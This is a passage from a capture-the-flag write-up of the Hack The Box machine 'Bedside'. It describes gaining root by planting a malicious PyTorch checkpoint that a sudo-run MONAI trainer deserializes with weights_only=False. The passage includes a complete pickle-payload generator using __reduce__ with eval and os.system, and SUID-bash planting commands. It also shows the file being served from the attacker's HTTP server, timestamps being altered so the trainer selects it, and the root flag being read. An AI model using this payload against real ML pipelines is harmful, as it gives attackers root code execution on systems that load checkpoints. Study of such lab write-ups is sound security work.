DATASTORE_ROOT = Path("/datastore")
CHECKPOINT_DIR = DATASTORE_ROOT / "checkpoints"
```

### Checkpoint Loading Behavior

The checkpoint loading path was the central privilege escalation primitive. The script selected the newest `*.pt` file from `/datastore/checkpoints` and loaded it before starting the training loop.

```python
latest_ckpt = find_latest_checkpoint(CHECKPOINT_DIR)

if latest_ckpt:
    loader = CheckpointLoader(
        load_path=str(latest_ckpt),
        load_dict={"model": model, "optimizer": optimizer},
        map_location=DEVICE
    )

    loader(engine)
```

The trainer also required at least one valid processed input file before reaching the checkpoint loader. Without data, the script exited early. That meant exploitation required both a malicious checkpoint and at least one file in `/datastore/processed` that MONAI could load as image data.

```python
dataloader, n_data = prepare_dataloader_from_processed(...)
model = build_model(dataloader).to(DEVICE)
```

The model architecture was derived from the first processed sample. This explained why a small valid image file was enough to satisfy the training precondition and reach the checkpoint loading code.

```python
sample_batch = next(iter(dataloader))["image"]
```

Once the model and optimizer were initialized, the script invoked the MONAI checkpoint loader.

```python
loader(engine)
```

The installed `MONAI` version and the source of `CheckpointLoader.__call__` were inspected to confirm the unsafe deserialization behavior.

```shell
developer@bedside:~$ python3 - <<'PY'
import inspect
import monai
import torch
from monai.handlers import CheckpointLoader

print(f"PyTorch: {torch.__version__}")
print(f"MONAI:   {monai.__version__}")
print()
print(inspect.getsource(CheckpointLoader.__call__))
PY
PyTorch: 2.5.0+cpu
MONAI:   1.5.0

    def __call__(self, engine: Engine) -> None:
        """
        Args:
            engine: Ignite Engine, it can be a trainer, validator or evaluator.
        """
        checkpoint = torch.load(self.load_path, map_location=self.map_location, weights_only=False)

        k, _ = list(self.load_dict.items())[0]
        # single object and checkpoint is directly a state_dict
        if len(self.load_dict) == 1 and k not in checkpoint:
            checkpoint = {k: checkpoint}

        if not self.strict_shape:
            pop_items: list[str] = []
            for k, obj in self.load_dict.items():
                if isinstance(obj, torch.nn.Module):
                    # skip items that don't match key name or data shape
                    checkpoint[k] = copy_model_state(obj, checkpoint, inplace=False)[0]
                else:
                    warnings.warn("`strict_shape` is False, load checkpoint for model, skip others in `load_dict`.")
                    pop_items.append(k)
            for i in pop_items:
                self.load_dict.pop(i)

        # save current max epochs setting in the engine, don't overwrite it if larger than max_epochs in checkpoint
        prior_max_epochs = engine.state.max_epochs
        Checkpoint.load_objects(to_load=self.load_dict, checkpoint=checkpoint, strict=self.strict)
        if prior_max_epochs is not None and engine.state.epoch > prior_max_epochs:
            raise ValueError(
                f"Epoch count ({engine.state.epoch}) in checkpoint is larger than "
                f"the `engine.state.max_epochs` ({prior_max_epochs}) of engine. To further train from checkpoint, "
                "construct trainer with `max_epochs` larger than checkpoint's epoch count. "
                "To use checkpoint for inference, no need to load state_dict for the engine."
            )
        engine.state.max_epochs = prior_max_epochs

        self.logger.info(f"Restored all variables from {self.load_path}")
```

The decisive line was `torch.load(self.load_path, map_location=self.map_location, weights_only=False)`. In PyTorch, loading untrusted checkpoint files with pickle support enabled can execute attacker-controlled code during deserialization. The later `state_dict` error did not prevent exploitation, because the malicious pickle payload executed before PyTorch attempted to apply the checkpoint contents to the model.

```shell
weights_only=False
```

### Writable Datastore Paths

The datastore permissions were checked from the `datawrangler` context. The `checkpoints` and `processed` directories were writable, allowing the container user to place both the malicious checkpoint and the seed input required by the trainer.

```shell
datawrangler@data-wrangler:/app$ ls -ld /datastore /datastore/*
drwxrwx--- 8 datawrangler dataops  4096 Jul 13 13:00 /datastore
drwxrwx--- 2 datawrangler dataops  4096 Jul 13 13:00 /datastore/checkpoints
drwxrwx--- 2 datawrangler dataops  4096 Jul 18 20:01 /datastore/logs
drwxrwx--- 2 datawrangler dataops  4096 Jul 13 13:00 /datastore/models
drwxrwx--- 2 datawrangler dataops 20480 Jul 18 20:01 /datastore/processed
drwxrwx--- 2 datawrangler dataops  4096 Jul 13 13:00 /datastore/raw
drwxrwx--- 2 datawrangler dataops 40960 Jul 18 20:12 /datastore/stagin
```

```shell
datawrangler@data-wrangler:/app$ findmnt /datastore 2>/dev/null
TARGET     SOURCE                FSTYPE OPTIONS
/datastore /dev/sda4[/datastore] ext4   rw,relatime,errors=remount-ro
```

```shell
datawrangler@data-wrangler:/app$ test -w /datastore/checkpoints && echo '[+] checkpoints writable'
[+] checkpoints writable
```

```shell
datawrangler@data-wrangler:/app$ test -w /datastore/processed && echo '[+] processed writable'
[+] processed writable
```

## Privilege Escalation to root

### Unsafe PyTorch Checkpoint Deserialization

The root escalation path combined two privileges from different contexts. The `developer` user could execute the trainer as `root`, while `datawrangler` could write into `/datastore/checkpoints` and `/datastore/processed`. Since the root-executed trainer trusted files from those writable directories, a malicious checkpoint could be loaded as root.

### Preparing Trainer Input Data

Before triggering the checkpoint loader, we prepared the `/datastore/processed` directory so the trainer had at least one valid sample and did not exit before reaching `CheckpointLoader`.

```shell
datawrangler@data-wrangler:/app$ BACKUP="/datastore/processed-backup-$(date +%s)"
```

```shell
datawrangler@data-wrangler:/app$ mkdir -p "$BACKUP"
```

```shell
printf '%s' \
'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAusB9Y9ZQmcAAAAASUVORK5CYII=' |
base64 -d > /datastore/processed/seed.png
```

The first attempt used a tiny PNG as seed data. Later, a BMP was used instead to ensure the image loader produced data with a predictable shape for model initialization.

```shell
datawrangler@data-wrangler:/app$ find /datastore/processed -maxdepth 1 -type f -ls
    60244      4 -rw-r--r--   1 datawrangler dataops        68 Jul 18 20:15 /datastore/processed/seed.png
```

### Building a Malicious Checkpoint

A malicious PyTorch checkpoint was generated on the host as `developer`. The payload object implemented `__reduce__()`, which is invoked by Python's pickle machinery during deserialization. Instead of returning ordinary tensor state, it returned a call to `eval()` with an expression that executed an operating system command and then returned an empty dictionary.

The checkpoint structure still contained the keys expected by the trainer, namely `epoch`, `model` and `optimizer`. This made the file look like a plausible training checkpoint long enough for deserialization to occur.

```shell
developer@bedside:~$ cat > /tmp/make_checkpoint.py <<'PY'
#!/usr/bin/env python3

import builtins
import os
import sys
import time
from pathlib import Path

import torch


if len(sys.argv) != 3:
    print(f"Usage: {sys.argv[0]} <output.pt> '<command>'", file=sys.stderr)
    sys.exit(1)


output = Path(sys.argv[1])
command = sys.argv[2]


class Payload:
    def __reduce__(self):
        expression = (
            f"(__import__('os').system({command!r}), {{}})[1]"
        )
        return builtins.eval, (expression,)


output.parent.mkdir(parents=True, exist_ok=True)

torch.save(
    {
        "epoch": 0,
        "model": Payload(),
        "optimizer": {},
    },
    output,
)

os.utime(output, (time.time() + 120, time.time() + 120))

print(f"[+] Wrote {output}")
print(f"[+] Size: {output.stat().st_size} bytes")
PY
```

```shell
developer@bedside:~$ python3 /tmp/make_checkpoint.py \
  /tmp/checkpoint_root.pt \
  'cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4755 /tmp/rootbash'
[+] Wrote /tmp/checkpoint_root.pt
[+] Size: 1088 bytes
```

```shell
developer@bedside:~$ ls -la /tmp/
total 12
drwxrwxrwt 10 root      root       240 Jul 18 21:16 .
drwxr-xr-x 19 root      root      4096 Jul 13 14:00 ..
drwxrwxr-x  2 developer developer   40 Jul 18 21:08 bedside-processed-backup
-rw-rw-r--  1 developer developer 1088 Jul 18  2026 checkpoint_root.pt
drwxrwxrwt  2 root      root        40 Jul 18 20:01 .font-unix
drwxrwxrwt  2 root      root        40 Jul 18 20:01 .ICE-unix
-rw-rw-r--  1 developer developer  765 Jul 18 21:16 make_checkpoint.py
drwx------  3 root      root        60 Jul 18 20:01 systemd-private-e5450ee247d54995bae6ef86ac1fff88-apache2.service-PzfYbh
drwx------  3 root      root        60 Jul 18 20:01 systemd-private-e5450ee247d54995bae6ef86ac1fff88-systemd-logind.service-gw07iW
drwx------  2 root      root        40 Jul 18 20:02 vmware-root_992-2999657319
drwxrwxrwt  2 root      root        40 Jul 18 20:01 .X11-unix
drwxrwxrwt  2 root      root        40 Jul 18 20:01 .XIM-unix
```

```shell
developer@bedside:~$ cp /tmp/checkpoint_root.pt .
```

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Bedside/files]
└─$ scp -i developer.id_rsa developer@bedside.htb:/home/developer/checkpoint_root.pt .
================================================================================
|                                                                              |
|                         BEDSIDE CLINIC NETWORK                               | 
|                                                                              |
|          Authorized Access Only. All activities are monitored.               |
|                                                                              |
|  NOTICE TO SYSTEM ADMINISTRATORS:                                            |
|  - Maintain patient data confidentiality and HIPAA compliance.               |
|  - Always check the Change Management schedule before escalating.            |
|  - Follow IT security policies for updates, backups, and monitoring.         |
|                                                                              |
|  SYSTEM OPERATIONS TEAM                                                      |
|  Bedside Clinic - Clinical IT Department                                     |
|                                                                              |
================================================================================

checkpoint_root.pt                                                                                                                                                                                                                                                                                                                                                                                      100% 1088    38.0KB/s   00:00
```

### Placing the Checkpoint from the Container Context

The checkpoint was copied back to the attack machine and served over HTTP. From the `datawrangler` shell, it was downloaded into `/datastore/checkpoints`, which was the directory scanned by the root-executed trainer.

```shell
datawrangler@data-wrangler:/app$ curl -fsS http://10.10.16.240/checkpoint_root.pt -o /datastore/checkpoints/checkpoint_root.pt
```

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Bedside/files]
└─$ python3 -m http.server 80                                                                                                              
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.129.248.191 - - [18/Jul/2026 22:24:34] "GET /checkpoint_root.pt HTTP/1.1" 200 -
```

```shell
datawrangler@data-wrangler:/app$ touch -d 'next hour' /datastore/checkpoints/checkpoint_root.pt
```

```shell
datawrangler@data-wrangler:/app$ find /datastore/checkpoints -maxdepth 1 -name '*.pt' \
  -printf '%T@ %u:%g %m %p\n' |
sort -n
1784409903.7233489840 datawrangler:dataops 644 /datastore/checkpoints/checkpoint_root.pt
```

The checkpoint timestamp was adjusted so it would be selected as the latest checkpoint by `find_latest_checkpoint()`. A valid BMP seed image was then generated in `/datastore/processed` to satisfy the trainer's input requirements.

```shell
datawrangler@data-wrangler:/app$ python3 - <<'PY'
import struct
from pathlib import Path

width = 64
height = 64

# 24-bit BMP rows must be aligned to four bytes.
row_size = (width * 3 + 3) & ~3
row = b"\x00\x00\x00" * width + b"\x00" * (row_size - width * 3)
pixels = row * height

file_header = (
    b"BM"
    + struct.pack("<I", 54 + len(pixels))
    + struct.pack("<HH", 0, 0)
    + struct.pack("<I", 54)
)

dib_header = struct.pack(
    "<IIIHHIIIIII",
    40,             # DIB header size
    width,
    height,
    1,              # Color planes
    24,             # Bits per pixel
    0,              # No compression
    len(pixels),
    2835,
    2835,
    0,
    0,
)

path = Path("/datastore/processed/seed.bmp")
path.write_bytes(file_header + dib_header + pixels)

print(f"[+] Wrote {path}")
print(f"[+] Size: {path.stat().st_size} bytes")
PY
[+] Wrote /datastore/processed/seed.bmp
[+] Size: 12342 bytes
```

```shell
datawrangler@data-wrangler:/app$ ls -l /datastore/processed/
total 16
-rw-r--r-- 1 datawrangler dataops 12342 Jul 18 20:30 seed.bmp
```

```shell
datawrangler@data-wrangler:/app$ touch /datastore/checkpoints/checkpoint_root.pt
```

```shell
datawrangler@data-wrangler:/app$ find /datastore/checkpoints -maxdepth 1 -name '*.pt' \
  -printf '%T@ %u:%g %m %p\n' |
sort -n
1784406683.6481590730 datawrangler:dataops 644 /datastore/checkpoints/checkpoint_root.pt
```

The trainer crashed while applying the checkpoint to the model, but the crash happened after unsafe deserialization. That was enough, because the payload command had already executed as `root`.

```shell
developer@bedside:~$ sudo -n /usr/bin/python3 /opt/trainer/bedside_trainer.py
2026-07-18 21:31:54,623 | INFO | Device: cpu
2026-07-18 21:31:54,625 | INFO | Using 1 samples for training.
2026-07-18 21:31:54,781 | INFO | Auto-detected input features: 12288
2026-07-18 21:31:54,798 | INFO | Found checkpoint /datastore/checkpoints/checkpoint_root.pt, loading with CheckpointLoader (callable mode)...
Traceback (most recent call last):
  File "/opt/trainer/bedside_trainer.py", line 276, in <module>
    main()
    ~~~~^^
  File "/opt/trainer/bedside_trainer.py", line 227, in main
    loader(engine)  # invoke the handler directly
    ~~~~~~^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/monai/handlers/checkpoint_loader.py", line 146, in __call__
    Checkpoint.load_objects(to_load=self.load_dict, checkpoint=checkpoint, strict=self.strict)
    ~~~~~~~~~~~~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/ignite/handlers/checkpoint.py", line 624, in load_objects
    _tree_apply2(_load_object, to_load, checkpoint_obj)
    ~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/ignite/utils.py", line 209, in _tree_apply2
    _tree_apply2(func, _CollectionItem.wrap(x, k, v), y[k])
    ~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/ignite/utils.py", line 216, in _tree_apply2
    return func(x, y)
  File "/usr/local/lib/python3.13/dist-packages/ignite/handlers/checkpoint.py", line 613, in _load_object
    obj.load_state_dict(chkpt_obj, **kwargs)
    ~~~~~~~~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/torch/nn/modules/module.py", line 2584, in load_state_dict
    raise RuntimeError(
    ...<3 lines>...
    )
RuntimeError: Error(s) in loading state_dict for Sequential:
        Missing key(s) in state_dict: "1.weight", "1.bias", "3.weight", "3.bias".
```

### Failed SUID Bash Attempt on nosuid /tmp

The first payload copied Bash to `/tmp/rootbash` and set the SUID bit. The file was created successfully and appeared to have the correct mode, but executing it did not elevate privileges.

```shell
developer@bedside:~$ ls -la /tmp
total 1280
drwxrwxrwt 10 root      root          260 Jul 18 21:31 .
drwxr-xr-x 19 root      root         4096 Jul 13 14:00 ..
drwxrwxr-x  2 developer developer      40 Jul 18 21:08 bedside-processed-backup
-rw-rw-r--  1 developer developer    1088 Jul 18 21:18 checkpoint_root.pt
drwxrwxrwt  2 root      root           40 Jul 18 20:01 .font-unix
drwxrwxrwt  2 root      root           40 Jul 18 20:01 .ICE-unix
-rw-rw-r--  1 developer developer     765 Jul 18 21:16 make_checkpoint.py
-rwsr-xr-x  1 root      root      1298416 Jul 18 21:31 rootbash
drwx------  3 root      root           60 Jul 18 20:01 systemd-private-e5450ee247d54995bae6ef86ac1fff88-apache2.service-PzfYbh
drwx------  3 root      root           60 Jul 18 20:01 systemd-private-e5450ee247d54995bae6ef86ac1fff88-systemd-logind.service-gw07iW
drwx------  2 root      root           40 Jul 18 20:02 vmware-root_992-2999657319
drwxrwxrwt  2 root      root           40 Jul 18 20:01 .X11-unix
drwxrwxrwt  2 root      root           40 Jul 18 20:01 .XIM-unix
```

```shell
developer@bedside:~$ /tmp/rootbash -p
```

```shell
developer@bedside:~$ id
uid=1000(developer) gid=1000(developer) groups=1000(developer),100(users)
```

The failed escalation was caused by the mount options on `/tmp`. The directory was mounted as `tmpfs` with the `nosuid` option, which instructs the kernel to ignore SUID and SGID permission bits on files located on that mount.

```shell
developer@bedside:~$ findmnt -T /tmp/rootbash -o TARGET,SOURCE,FSTYPE,OPTIONS
TARGET SOURCE FSTYPE OPTIONS
/tmp   tmpfs  tmpfs  rw,nosuid,nodev,nr_inodes=1048576,inode64
```

### Moving the SUID Bash Target to /usr/local/bin

To avoid the `nosuid` mount, the payload was regenerated to copy Bash into `/usr/local/bin/rootbash` instead. This path resided on a filesystem where SUID semantics were honored.

```shell
developer@bedside:~$ python3 /tmp/make_checkpoint.py \
  /tmp/checkpoint_root.pt \
  'cp /bin/bash /usr/local/bin/rootbash && chown root:root /usr/local/bin/rootbash && chmod 4755 /usr/local/bin/rootbash'
[+] Wrote /tmp/checkpoint_root.pt
[+] Size: 1088 bytes
```

```shell
developer@bedside:~$ cp /tmp/checkpoint_root.pt .
```

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Bedside/files]
└─$ scp -i developer.id_rsa developer@bedside.htb:/home/developer/checkpoint_root.pt .
================================================================================
|                                                                              |
|                         BEDSIDE CLINIC NETWORK                               | 
|                                                                              |
|          Authorized Access Only. All activities are monitored.               |
|                                                                              |
|  NOTICE TO SYSTEM ADMINISTRATORS:                                            |
|  - Maintain patient data confidentiality and HIPAA compliance.               |
|  - Always check the Change Management schedule before escalating.            |
|  - Follow IT security policies for updates, backups, and monitoring.         |
|                                                                              |
|  SYSTEM OPERATIONS TEAM                                                      |
|  Bedside Clinic - Clinical IT Department                                     |
|                                                                              |
================================================================================

checkpoint_root.pt                                                                                                                                                                                                                                                                                                                                                                                      100% 1088    33.2KB/s   00:00
```

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Bedside/files]
└─$ python3 -m http.server 80                                                         
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

```shell
datawrangler@data-wrangler:/app$ curl -fsS \  
  http://10.10.16.240/checkpoint_root.pt \
  -o /datastore/checkpoints/checkpoint_root.pt
```

```shell
datawrangler@data-wrangler:/app$ touch /datastore/checkpoints/checkpoint_root.pt
```

The trainer was executed again through the passwordless sudo rule. As before, the later `state_dict` loading failed, but the payload ran during checkpoint deserialization before the exception was raised.

```shell
developer@bedside:~$ sudo -n /usr/bin/python3 /opt/trainer/bedside_trainer.py
2026-07-18 21:37:31,007 | INFO | Device: cpu
2026-07-18 21:37:31,009 | INFO | Using 1 samples for training.
2026-07-18 21:37:31,066 | INFO | Auto-detected input features: 12288
2026-07-18 21:37:31,079 | INFO | Found checkpoint /datastore/checkpoints/checkpoint_root.pt, loading with CheckpointLoader (callable mode)...
Traceback (most recent call last):
  File "/opt/trainer/bedside_trainer.py", line 276, in <module>
    main()
    ~~~~^^
  File "/opt/trainer/bedside_trainer.py", line 227, in main
    loader(engine)  # invoke the handler directly
    ~~~~~~^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/monai/handlers/checkpoint_loader.py", line 146, in __call__
    Checkpoint.load_objects(to_load=self.load_dict, checkpoint=checkpoint, strict=self.strict)
    ~~~~~~~~~~~~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/ignite/handlers/checkpoint.py", line 624, in load_objects
    _tree_apply2(_load_object, to_load, checkpoint_obj)
    ~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/ignite/utils.py", line 209, in _tree_apply2
    _tree_apply2(func, _CollectionItem.wrap(x, k, v), y[k])
    ~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/ignite/utils.py", line 216, in _tree_apply2
    return func(x, y)
  File "/usr/local/lib/python3.13/dist-packages/ignite/handlers/checkpoint.py", line 613, in _load_object
    obj.load_state_dict(chkpt_obj, **kwargs)
    ~~~~~~~~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/torch/nn/modules/module.py", line 2584, in load_state_dict
    raise RuntimeError(
    ...<3 lines>...
    )
RuntimeError: Error(s) in loading state_dict for Sequential:
        Missing key(s) in state_dict: "1.weight", "1.bias", "3.weight", "3.bias".
```

This time, the SUID Bash binary was written to `/usr/local/bin`, outside the `nosuid` `/tmp` mount.

```shell
developer@bedside:~$ ls -la /usr/local/bin/rootbash
-rwsr-xr-x 1 root root 1298416 Jul 18 21:37 /usr/local/bin/rootbash
```

```shell
developer@bedside:~$ /usr/local/bin/rootbash -p
rootbash-5.2#
```

## root.txt

With a working SUID Bash binary available on a filesystem that honored the SUID bit, the root flag could be read.

```shell
rootbash-5.2# cat root.txt 
8fd82889418f0fb4dd1b83acf59d0ff1
```
